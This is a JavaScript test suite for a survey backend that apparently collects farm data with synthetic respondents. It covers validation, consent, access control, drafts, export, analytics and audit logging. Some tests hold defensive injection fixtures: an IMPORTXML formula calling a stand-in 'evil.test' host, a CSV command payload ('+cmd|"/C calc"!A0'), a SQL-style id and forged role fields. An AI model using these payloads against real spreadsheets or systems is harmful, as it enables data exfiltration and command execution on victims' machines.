import { test } from 'node:test';
import assert from 'node:assert/strict';
import { randomUUID } from 'node:crypto';
import { loadGas } from './helpers.mjs';

// Synthetic data only.
function env(props = {}) {
  const e = loadGas({ props: { APP_ENV: 'dev', ...props } });
  e.gas.setupSpreadsheet();
  const sessions = {};
  const login = (name, role) => {
    const id = randomUUID().replace(/-/g, '') + randomUUID().replace(/-/g, '');
    const uid = 'U' + randomUUID().replace(/-/g, '');
    e.cache.set('sess:' + id, JSON.stringify({ uid, sub: name, email: name + '@example.test', name, role }));
    sessions[name] = { id, uid };
    return id;
  };
  const api = (body) => JSON.parse(e.gas.doPost({ postData: { contents: JSON.stringify(body) } }).text);
  const sheet = (n) => [...e.sheets.values()][0].getSheetByName(n);
  const table = (n) => {
    const sh = sheet(n);
    const [h, ...rows] = sh.rows;
    return rows.map((r) => Object.fromEntries(h.map((k, i) => [k, r[i]])));
  };
  return { ...e, login, api, sheet, table, sessions };
}

const CONSENT = { consent: true, consentVersion: '0.1-draft' };
const answers = {
  A01: { status: 'ANSWERED', value: 'Penternak Ujian' },
  A02: { status: 'ANSWERED', value: 'Ladang Sintetik' },
  A06: { status: 'ANSWERED', value: '5', unit: 'tahun' },
  A07: { status: 'ANSWERED', value: '1200' },
  B04: { status: 'ANSWERED', rows: [{ type: 'Bateri', length: '60', width: '40', height: '25' }] },
  F07: { status: 'DECLINED' },
};

test('survey definition requires a session and is marked provisional', () => {
  const t = env();
  assert.deepEqual(t.api({ action: 'survey', sessionId: 'f'.repeat(64) }), { ok: false, code: 'UNAUTHENTICATED' });
  const res = t.api({ action: 'survey', sessionId: t.login('r1', 'respondent') });
  assert.equal(res.data.fields.length, 36);
  assert.equal(res.data.approvalStatus, 'PROVISIONAL - NOT APPROVED');
  assert.equal(res.data.collectionOpen, false);
  assert.equal(res.data.sections.length, 6);
});

test('sessions without a server-issued user id are rejected', () => {
  const t = env();
  const id = 'a'.repeat(64);
  t.cache.set('sess:' + id, JSON.stringify({ email: 'x@example.test', role: 'owner' }));
  assert.equal(t.api({ action: 'adminStats', sessionId: id }).code, 'UNAUTHENTICATED');
});

test('answers are strictly validated', () => {
  const t = env();
  const s = t.login('r1', 'respondent');
  const bad = [
    { Z99: { status: 'ANSWERED', value: 'x' } },
    { A01: { status: 'MAYBE' } },
    { A01: { status: 'ANSWERED', value: 'x'.repeat(201) } },
    { A01: { status: 'ANSWERED', value: 42 } },
    { A01: 'plain string' },
    { A07: { status: 'ANSWERED', value: '1e5' } },
    { A07: { status: 'ANSWERED', value: '99999999999' } },
    { A06: { status: 'ANSWERED', value: '5', unit: 'dekad' } },
    { B04: { status: 'ANSWERED', rows: Array(11).fill({ type: 'x' }) } },
    { __proto__: null, constructor: { status: 'ANSWERED', value: 'x' } },
  ];
  for (const a of bad) {
    const r = t.api({ action: 'submit', sessionId: s, answers: a, idempotencyKey: randomUUID(), ...CONSENT });
    assert.equal(r.code, 'VALIDATION', JSON.stringify(a));
  }
  assert.equal(t.table('RESPONSES').length, 0);
});

test('consent is required for every submission', () => {
  const t = env();
  const s = t.login('r1', 'respondent');
  for (const c of [{}, { consent: true }, { consent: 'true', consentVersion: '0.1-draft' }, { consent: true, consentVersion: 'old' }]) {
    assert.equal(t.api({ action: 'submit', sessionId: s, answers, idempotencyKey: randomUUID(), ...c }).code, 'CONSENT_REQUIRED');
  }
});

test('self submission: TEST while collection is closed, actor from session, idempotent, formula-safe', () => {
  const t = env();
  const s = t.login('r1', 'respondent');
  const key = randomUUID();
  const evil = { ...answers, A03: { status: 'ANSWERED', value: '=IMPORTXML("https://evil.test","//a")' } };
  const body = { action: 'submit', sessionId: s, answers: evil, idempotencyKey: key, submitted_by: 'Uattacker', role: 'owner', ...CONSENT };
  const r1 = t.api(body);
  assert.equal(r1.ok, true);
  assert.equal(r1.data.status, 'TEST');
  const r2 = t.api(body);
  assert.equal(r2.data.responseId, r1.data.responseId);
  assert.equal(r2.data.duplicate, true);
  const rows = t.table('RESPONSES');
  assert.equal(rows.length, 1);
  assert.equal(rows[0].submitted_by, t.sessions.r1.uid);
  assert.equal(rows[0].submitted_by_role, 'respondent');
  assert.equal(rows[0].collection_method, 'SELF');
  assert.equal(rows[0].A03, '=IMPORTXML("https://evil.test","//a")');
  assert.equal(rows[0].A06__unit, 'tahun');
  assert.equal(rows[0].A07__num, 1200);
  assert.equal(rows[0].F07__status, 'DECLINED');
  for (const n of ['RESPONSES', 'FARMS', 'AUDIT_LOG']) assert.deepEqual(t.sheet(n).formulas, [], `${n} formula injected`);
  assert.equal(t.table('CAGE_DIMENSIONS').length, 1);
  assert.equal(t.table('FARMS')[0].link_status, 'SELF');
});

test('submissions are SUBMITTED only when the owner opens collection', () => {
  const t = env({ COLLECTION_OPEN: 'true' });
  const r = t.api({ action: 'submit', sessionId: t.login('r1', 'respondent'), answers, idempotencyKey: randomUUID(), ...CONSENT });
  assert.equal(r.data.status, 'SUBMITTED');
  const t2 = env({ COLLECTION_OPEN: 'TRUE' });
  assert.equal(t2.api({ action: 'submit', sessionId: t2.login('r1', 'respondent'), answers, idempotencyKey: randomUUID(), ...CONSENT }).data.status, 'TEST');
});

test('respondents cannot reach admin or owner operations', () => {
  const t = env();
  const r = t.login('r1', 'respondent');
  const a = t.login('a1', 'admin');
  for (const action of ['adminSearchFarms', 'adminSubmitAssisted', 'adminStats', 'adminList', 'adminGet', 'adminExport', 'ownerAudit']) {
    assert.equal(t.api({ action, sessionId: r, q: 'la', answers, meta: {}, idempotencyKey: randomUUID(), ...CONSENT }).code, 'FORBIDDEN', action);
  }
  assert.equal(t.api({ action: 'ownerAudit', sessionId: a }).code, 'FORBIDDEN');
  assert.equal(t.api({ action: 'saveDraft', sessionId: r, method: 'ASSISTED', answers: {} }).code, 'FORBIDDEN');
});

test('drafts: own only, revision-checked, deletable', () => {
  const t = env();
  const r1 = t.login('r1', 'respondent');
  const r2 = t.login('r2', 'respondent');
  const d = t.api({ action: 'saveDraft', sessionId: r1, answers: { A02: { status: 'ANSWERED', value: 'Ladang A' } } }).data;
  assert.equal(d.revision, 1);
  const u = t.api({ action: 'saveDraft', sessionId: r1, draftId: d.draftId, revision: 1, answers: { A02: { status: 'ANSWERED', value: 'Ladang B' } } });
  assert.equal(u.data.revision, 2);
  assert.equal(t.api({ action: 'saveDraft', sessionId: r1, draftId: d.draftId, revision: 1, answers: {} }).code, 'CONFLICT');
  for (const action of ['getDraft', 'deleteDraft']) {
    assert.equal(t.api({ action, sessionId: r2, draftId: d.draftId }).code, 'NOT_FOUND', action);
  }
  assert.equal(t.api({ action: 'saveDraft', sessionId: r2, draftId: d.draftId, revision: 2, answers: {} }).code, 'NOT_FOUND');
  assert.deepEqual(t.api({ action: 'listDrafts', sessionId: r2 }).data, []);
  const mine = t.api({ action: 'listDrafts', sessionId: r1 }).data;
  assert.equal(mine.length, 1);
  assert.equal(mine[0].label, 'Ladang B');
  assert.equal(t.api({ action: 'getDraft', sessionId: r1, draftId: d.draftId }).data.answers.A02.value, 'Ladang B');
  t.api({ action: 'deleteDraft', sessionId: r1, draftId: d.draftId });
  assert.deepEqual(t.api({ action: 'listDrafts', sessionId: r1 }).data, []);
});

test('submitting closes the linked draft', () => {
  const t = env();
  const s = t.login('r1', 'respondent');
  const d = t.api({ action: 'saveDraft', sessionId: s, answers: {} }).data;
  t.api({ action: 'submit', sessionId: s, draftId: d.draftId, answers, idempotencyKey: randomUUID(), ...CONSENT });
  assert.deepEqual(t.api({ action: 'listDrafts', sessionId: s }).data, []);
});

test('assisted submission: verified officer, separate respondent, visit record, duplicate farm check', () => {
  const t = env();
  const a = t.login('a1', 'admin');
  const meta = { farmName: 'Ladang Sintetik Dua', ownerName: 'Pemilik Ujian', respondentName: 'Pekerja Ujian', visitDate: '2026-12-01' };
  const r = t.api({ action: 'adminSubmitAssisted', sessionId: a, meta, answers, idempotencyKey: randomUUID(), ...CONSENT });
  assert.equal(r.ok, true);
  const resp = t.table('RESPONSES')[0];
  assert.equal(resp.collection_method, 'ASSISTED');
  assert.equal(resp.submitted_by, t.sessions.a1.uid);
  assert.equal(resp.respondent_name, 'Pekerja Ujian');
  assert.equal(resp.respondent_email, '');
  const visit = t.table('FIELD_VISITS')[0];
  assert.equal(visit.officer_user_id, t.sessions.a1.uid);
  assert.equal(visit.response_id, r.data.responseId);

  const dup = t.api({ action: 'adminSubmitAssisted', sessionId: a, meta: { ...meta, farmName: '  ladang  sintetik DUA ' }, answers, idempotencyKey: randomUUID(), ...CONSENT });
  assert.equal(dup.code, 'DUPLICATE_FARM');
  assert.match(dup.farmId, /^F-/);
  const forced = t.api({ action: 'adminSubmitAssisted', sessionId: a, meta: { ...meta, confirmNewFarm: true }, answers, idempotencyKey: randomUUID(), ...CONSENT });
  assert.equal(forced.ok, true);
  const existing = t.api({ action: 'adminSubmitAssisted', sessionId: a, meta: { farmId: dup.farmId, respondentName: 'X', visitDate: '2026-12-02' }, answers, idempotencyKey: randomUUID(), ...CONSENT });
  assert.equal(existing.ok, true);
  assert.equal(t.table('FARMS').length, 2);

  const ghost = t.api({ action: 'adminSubmitAssisted', sessionId: a, meta: { farmId: 'F-' + randomUUID(), respondentName: 'X', visitDate: '2026-12-02' }, answers, idempotencyKey: randomUUID(), ...CONSENT });
  assert.equal(ghost.code, 'NOT_FOUND');
  for (const visitDate of ['2099-01-01', '01/12/2026', '', undefined]) {
    const bad = t.api({ action: 'adminSubmitAssisted', sessionId: a, meta: { ...meta, visitDate, confirmNewFarm: true }, answers, idempotencyKey: randomUUID(), ...CONSENT });
    assert.equal(bad.code, 'VALIDATION', String(visitDate));
  }
  const found = t.api({ action: 'adminSearchFarms', sessionId: a, q: 'sintetik' }).data;
  assert.equal(found.length, 2);
});

test('dashboard, record view and audit trail', () => {
  const t = env();
  const a = t.login('a1', 'admin');
  const o = t.login('o1', 'owner');
  t.api({ action: 'submit', sessionId: t.login('r1', 'respondent'), answers, idempotencyKey: randomUUID(), ...CONSENT });
  const stats = t.api({ action: 'adminStats', sessionId: a }).data;
  assert.equal(stats.responses, 1);
  assert.equal(stats.test, 1);
  assert.equal(stats.self, 1);
  const list = t.api({ action: 'adminList', sessionId: a, page: 0 }).data;
  assert.equal(list.items[0].farmName, 'Ladang Sintetik');
  const rec = t.api({ action: 'adminGet', sessionId: a, responseId: list.items[0].responseId }).data;
  assert.equal(rec.answers.A07.value, '1200');
  assert.equal(rec.answers.B04.rows.length, 1);
  assert.equal(t.api({ action: 'adminGet', sessionId: a, responseId: "R-'; DROP" }).code, 'NOT_FOUND');
  const audit = t.api({ action: 'ownerAudit', sessionId: o }).data.items.map((x) => x.action);
  assert.ok(audit.includes('SUBMIT_SELF') && audit.includes('VIEW_RESPONSE'));
  const auditText = JSON.stringify(t.sheet('AUDIT_LOG').raw);
  assert.doesNotMatch(auditText, /Ladang Sintetik|Penternak Ujian|1200/, 'audit must not contain answers');
});

test('CSV export excludes TEST by default and neutralises formulas', () => {
  const t = env();
  const a = t.login('a1', 'admin');
  const evil = { ...answers, A02: { status: 'ANSWERED', value: '+cmd|"/C calc"!A0' } };
  t.api({ action: 'submit', sessionId: t.login('r1', 'respondent'), answers: evil, idempotencyKey: randomUUID(), ...CONSENT });
  assert.equal(t.api({ action: 'adminExport', sessionId: a }).data.rows, 0);
  const all = t.api({ action: 'adminExport', sessionId: a, includeTest: true }).data;
  assert.equal(all.rows, 1);
  assert.match(all.csv, /"'\+cmd\|""\/C calc""!A0"/);
  for (const line of all.csv.split('\r\n')) {
    for (const cell of line.match(/"(?:[^"]|"")*"/g)) assert.doesNotMatch(cell, /^"[=+\-@]/);
  }
});

test('rate limits stop bulk submissions', () => {
  const t = env();
  const s = t.login('r1', 'respondent');
  const codes = [];
  for (let i = 0; i < 12; i++) codes.push(t.api({ action: 'submit', sessionId: s, answers, idempotencyKey: randomUUID(), ...CONSENT }).ok);
  const r = t.api({ action: 'submit', sessionId: s, answers, idempotencyKey: randomUUID(), ...CONSENT });
  assert.equal(r.code, 'RATE_LIMITED');
  assert.equal(t.table('RESPONSES').length, 10);
});

test('storage errors are masked and unconfigured storage fails closed', () => {
  const t = loadGas({ props: { APP_ENV: 'dev' } });
  const id = 'b'.repeat(64);
  t.cache.set('sess:' + id, JSON.stringify({ uid: 'U' + 'c'.repeat(32), role: 'respondent', email: 'x@example.test' }));
  const res = JSON.parse(t.gas.doPost({ postData: { contents: JSON.stringify({ action: 'myResponses', sessionId: id }) } }).text);
  assert.deepEqual(res, { ok: false, code: 'NOT_CONFIGURED' });
});

test('every provisional question has a Malay translation alongside the English label', () => {
  const t = env();
  const res = t.api({ action: 'survey', sessionId: t.login('r1', 'respondent') });
  for (const f of res.data.fields) {
    assert.ok(f.labelMs && f.labelEn, f.id);
    assert.equal(f.label, f.labelMs + ' / ' + f.labelEn);
  }
});

test('analytics: aggregates only, TEST excluded by default, unit-grouped numeric summaries', () => {
  const t = env({ COLLECTION_OPEN: 'true' });
  const a = t.login('a1', 'admin');
  const vals = ['100', '200', '600'];
  vals.forEach((v, i) => {
    const s = t.login('r' + i, 'respondent');
    t.api({ action: 'submit', sessionId: s, answers: { ...answers, A07: { status: 'ANSWERED', value: v }, A05: { status: 'ANSWERED', value: i ? 'Jepun' : 'jepun ' } }, idempotencyKey: randomUUID(), ...CONSENT });
  });
  const res = t.api({ action: 'adminAnalytics', sessionId: a }).data;
  assert.equal(res.total, 3);
  const a07 = res.numeric.find((x) => x.id === 'A07');
  assert.deepEqual([a07.n, a07.mean, a07.median, a07.min, a07.max], [3, 300, 200, 100, 600]);
  assert.equal(res.categorical.find((x) => x.id === 'A05').top[0].count, 3);
  assert.equal(res.byMethod.SELF, 3);
  assert.doesNotMatch(JSON.stringify(res), /Penternak Ujian|example\.test/, 'no identities in analytics');
  assert.equal(t.api({ action: 'adminAnalytics', sessionId: t.login('rx', 'respondent') }).code, 'FORBIDDEN');
});

test('corrections: admin only, revision-checked, previous values kept, audited', () => {
  const t = env();
  const a = t.login('a1', 'admin');
  const r = t.api({ action: 'submit', sessionId: t.login('r1', 'respondent'), answers, idempotencyKey: randomUUID(), ...CONSENT }).data;
  const upd = { action: 'adminUpdate', sessionId: a, responseId: r.responseId, revision: 1, reason: 'Salah taip', answers: { ...answers, A07: { status: 'ANSWERED', value: '1300' } } };
  assert.equal(t.api({ ...upd, sessionId: t.login('r2', 'respondent') }).code, 'FORBIDDEN');
  assert.equal(t.api({ ...upd, reason: '' }).code, 'VALIDATION');
  const ok = t.api(upd);
  assert.equal(ok.data.revision, 2);
  assert.equal(t.api(upd).code, 'CONFLICT');
  const rec = t.api({ action: 'adminGet', sessionId: a, responseId: r.responseId }).data;
  assert.equal(rec.answers.A07.value, '1300');
  assert.equal(rec.answers.B04.rows.length, 1);
  assert.equal(rec.revision, 2);
  const row = t.table('RESPONSES')[0];
  assert.match(String(row.created_at instanceof Date ? row.created_at.toISOString() : row.created_at), /^\d{4}-\d{2}-\d{2}T/);
  const hist = t.table('REVISIONS');
  assert.equal(hist.length, 1);
  assert.match(hist[0].previous_values_json, /"A07":"1200"/);
  assert.ok(t.table('AUDIT_LOG').some((e) => e.action === 'CORRECT_RESPONSE'));
});
